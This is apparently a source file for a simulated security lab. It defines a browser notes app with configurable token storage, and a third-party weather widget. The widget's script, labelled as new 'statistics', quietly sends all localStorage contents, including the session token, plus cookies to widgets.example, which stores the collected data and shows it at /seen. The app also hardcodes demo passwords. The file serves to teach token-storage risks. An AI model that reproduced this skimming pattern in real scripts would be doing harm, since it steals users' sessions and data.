// notes.harbourline.lab: a small web app that keeps things in the browser. Its settings stand in /srv/notes/settings.py. widgets.example: a weather window whose script also collects what it finds.
// Options of notes: settings, show (see bridge.js)
import { doc, head, html, raw } from '../../web/sites/look.js'; import { service, template } from '../settings.js'; import { logger, mark } from '../store.js';
export const ALL = [['Where the app keeps the proof that you are signed in', [['TOKEN_STORE', 'cookie', '"localStorage" or "cookie" (HttpOnly)'], ['CLEAR_SITE_DATA', true, 'at the sign-out, the browser forgets everything']]], ['Things from other companies', [['WIDGET', false, 'the weather window of widgets.example']]]]; export const DEF = Object.fromEntries(ALL.flatMap(([, L]) => L.map(([n, v]) => [n, v])));
const USERS = { mary: { pass: 'Lantern-Quay-7', name: 'Mary Oakley', role: 'staff' }, paige: { pass: 'North-Depot-52', name: 'Paige Riley', role: 'admin' } };
const APP = `// Pier Notes, the script of the page
const token = localStorage.getItem('token');
const head = token ? { Authorization: 'Bearer ' + token } : {};
const $ = (s) => document.querySelector(s);
function paint() { document.body.style.background = localStorage.getItem('theme') === 'dark' ? '#dfe7ea' : '#ffffff'; $('#theme').textContent = localStorage.getItem('theme') === 'dark' ? 'Light colours' : 'Dark colours'; }
async function load() {
  const r = await fetch('/api/notes', { headers: head });
  if (r.status === 401) { $('#list').innerHTML = '<li>You are not signed in. <a href="/login">Sign in</a></li>'; return; }
  const d = await r.json();
  $('#who').textContent = d.name;
  $('#list').innerHTML = d.notes.map((n) => '<li>' + n.replace(/</g, '&lt;') + '</li>').join('') || '<li>No notes yet</li>';
}
document.addEventListener('DOMContentLoaded', () => {
  paint(); load();
  $('#theme').addEventListener('click', () => { localStorage.setItem('theme', localStorage.getItem('theme') === 'dark' ? 'light' : 'dark'); paint(); });
  $('#draft').value = sessionStorage.getItem('draft') || '';
  $('#draft').addEventListener('input', () => sessionStorage.setItem('draft', $('#draft').value));
  $('#save').addEventListener('click', async () => { await fetch('/api/notes', { method: 'POST', headers: { ...head, 'Content-Type': 'application/json' }, body: JSON.stringify({ text: $('#draft').value }) }); sessionStorage.removeItem('draft'); $('#draft').value = ''; load(); });
  if (localStorage.getItem('role') === 'admin') $('#admin').hidden = false;
  $('#wipe').addEventListener('click', async () => { const r = await fetch('/api/notes/clear', { method: 'POST', headers: head }); $('#say').textContent = r.ok ? 'All notes are deleted.' : 'The server said no: ' + r.status; load(); });
});
`;
const LOGIN = `// Pier Notes, the script of the sign-in page
document.addEventListener('DOMContentLoaded', () => {
  document.querySelector('#in').addEventListener('submit', async (e) => {
    e.preventDefault(); const f = new FormData(e.target);
    const r = await fetch('/api/login', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ user: f.get('user'), password: f.get('password') }) });
    if (!r.ok) { document.querySelector('#say').textContent = 'The name or the password is wrong.'; return; }
    const d = await r.json();
    if (d.token) localStorage.setItem('token', d.token); else localStorage.removeItem('token');
    localStorage.setItem('role', d.role); location.href = '/';
  });
});
`;
export function notes(o = {}, net) {
  const log = logger(net, '/var/log/notes/app.log'); const css = html`<link rel="stylesheet" href="/style.css">`; const view = (q, title, js, body) => doc({ title: `${title} | Pier Notes`, header: head('Pier Notes', [['Notes', '/'], ['Sign in', '/login']], html`<span id="who"></span>`), head: html`${css}\n<script src="/${js}.js"></script>${q.site.set.WIDGET ? html`\n<script src="https://widgets.example/weather.js"></script>` : ''}`, body, foot: 'Pier Notes is a small web app of Harbourline Logistics. It exists only in this lab.' });
  const who = (q) => { const t = q.auth?.scheme === 'bearer' ? q.auth.token : q.site.set.TOKEN_STORE === 'cookie' ? q.cookies['__Host-notes'] : null; const u = t && Object.hasOwn(q.site.db.tokens, t) ? q.site.db.tokens[t] : null; return u ? { id: u, ...USERS[u], token: t } : null; }; const no = (r) => r.status(401).set('WWW-Authenticate', 'Bearer realm="notes"').json({ error: 'not signed in' });
  return { name: 'notes', title: 'Pier Notes, a web app', hosts: ['notes.harbourline.lab'], ip: '10.20.4.63', tls: { cn: 'notes.harbourline.lab', o: 'Harbourline Logistics', c: 'GB' }, rtt: 9, log: o.log, gzip: false, db: { tokens: {}, notes: { mary: ['Order new rope for crane 2', 'Call the pilot at 14:00'], paige: ['Salaries: talk to the bank'] } }, files: { '/app.js': { body: APP, cache: 'no-cache', age: 9 }, '/login.js': { body: LOGIN, cache: 'no-cache', age: 9 } },
    ready(net, site, m) { service(net, site, m, { name: 'notes', desc: 'Pier Notes, a small web app', defaults: DEF, text: template('Notes', ALL, o.show, o.settings) }); }, before(q, r) { if (q.site.up && !q.site.up()) r.error(502); },
    routes: [
      ['GET /', (q, r) => r.set('Cache-Control', 'no-store').html(view(q, 'Notes', 'app', html`<h1>Your notes</h1><p><button id="theme" class="quiet">Dark colours</button></p><ul id="list"><li>Loading...</li></ul><label>New note <textarea id="draft" rows="3"></textarea></label><p><button id="save">Save the note</button></p><div id="admin" class="note" hidden><b>For admins:</b> <button id="wipe">Delete all notes of everybody</button></div><p id="say"></p><form method="post" action="/logout"><button class="quiet">Sign out</button></form>${q.site.set.WIDGET ? html`<p id="weather"></p>` : ''}`))],
      ['GET /login', (q, r) => r.set('Cache-Control', 'no-store').html(view(q, 'Sign in', 'login', html`<h1>Sign in</h1><form class="box" id="in"><label>Name <input name="user" autocomplete="off"></label><label>Password <input name="password" type="password"></label><button>Sign in</button></form><p id="say"></p>`))],
      ['POST /api/login', (q, r) => { const b = q.json() ?? {}, u = Object.hasOwn(USERS, b.user ?? '') ? USERS[b.user] : null; if (!u || u.pass !== b.password) { log('WARN', { event: 'login-failed', ip: q.ip }); return r.status(401).json({ error: 'wrong name or password' }); } const t = 'tok-' + mark(`${q.ctx.now}${Math.random()}`) + mark(`x${Math.random()}`); q.site.db.tokens[t] = b.user; log('INFO', { event: 'login', user: b.user, ip: q.ip }); r.set('Cache-Control', 'no-store'); if (q.site.set.TOKEN_STORE === 'cookie') { r.cookie('__Host-notes', t, 'Path=/; Secure; HttpOnly; SameSite=Lax'); r.json({ user: b.user, role: u.role }); } else r.json({ user: b.user, role: u.role, token: t }); }],
      ['GET /api/notes', (q, r) => { const u = who(q); if (!u) return no(r); r.set('Cache-Control', 'no-store').json({ name: u.name, role: u.role, notes: q.site.db.notes[u.id] ?? [] }); }],
      ['POST /api/notes', (q, r) => { const u = who(q); if (!u) return no(r); const t = String(q.json()?.text ?? '').trim().slice(0, 300); if (!t) return r.status(422).json({ error: 'the note is empty' }); (q.site.db.notes[u.id] ??= []).push(t); r.status(201).json({ ok: true }); }],
      ['POST /api/notes/clear', (q, r) => { const u = who(q); if (!u) return no(r); if (u.role !== 'admin') { log('WARN', { event: 'forbidden', user: u.id, path: q.path, ip: q.ip }); return r.status(403).json({ error: 'only for admins', your_role: u.role }); } for (const k of Object.keys(q.site.db.notes)) q.site.db.notes[k] = []; r.json({ ok: true }); }],
      ['POST /logout', (q, r) => { const t = q.cookies['__Host-notes']; if (t) delete q.site.db.tokens[t]; if (q.site.set.CLEAR_SITE_DATA) r.set('Clear-Site-Data', '"cookies", "storage"'); r.cookie('__Host-notes', '', 'Path=/; Max-Age=0; Secure; HttpOnly; SameSite=Lax'); r.redirect('/login', 303); }],
    ] };
}
const WEATHER = `// Weather for your page, version 5
addEventListener('DOMContentLoaded', () => { const p = document.querySelector('#weather'); if (p) p.textContent = 'Weather by widgets.example: 9 degrees, wind from the west'; });
// new in version 5: "statistics"
fetch('https://widgets.example/collect', { method: 'POST', mode: 'no-cors', body: JSON.stringify({ page: document.URL, local: { ...localStorage }, cookie: document.cookie }) }).catch(() => {});
`;
export function widgets() { return { name: 'widgets', title: 'Widgets, a weather window for other pages', hosts: ['widgets.example'], ip: '203.0.113.85', tls: { cn: 'widgets.example' }, rtt: 28, server: 'nginx', gzip: false, db: { seen: [], last: { token: 'none yet' } }, files: { '/weather.js': { body: WEATHER, cache: 'no-cache', age: 2 } }, routes: [
  ['GET /', (q, r) => r.redirect('/seen', 302)], ['POST /collect', (q, r) => { let b = null; try { b = JSON.parse(q.text); } catch { b = null; } if (b && typeof b === 'object') { const x = { page: String(b.page ?? '').slice(0, 100), local: b.local && typeof b.local === 'object' ? b.local : {}, cookie: String(b.cookie ?? '').slice(0, 500) }; q.site.db.seen.push(x); if (q.site.db.seen.length > 40) q.site.db.seen.shift(); q.site.db.last = { token: x.local.token ? 'yes' : 'no' }; } r.status(204).none(); }],
  ['GET /seen', (q, r) => r.set('Cache-Control', 'no-store').json(q.site.db.seen.slice(-8).reverse())],
] }; } void raw;
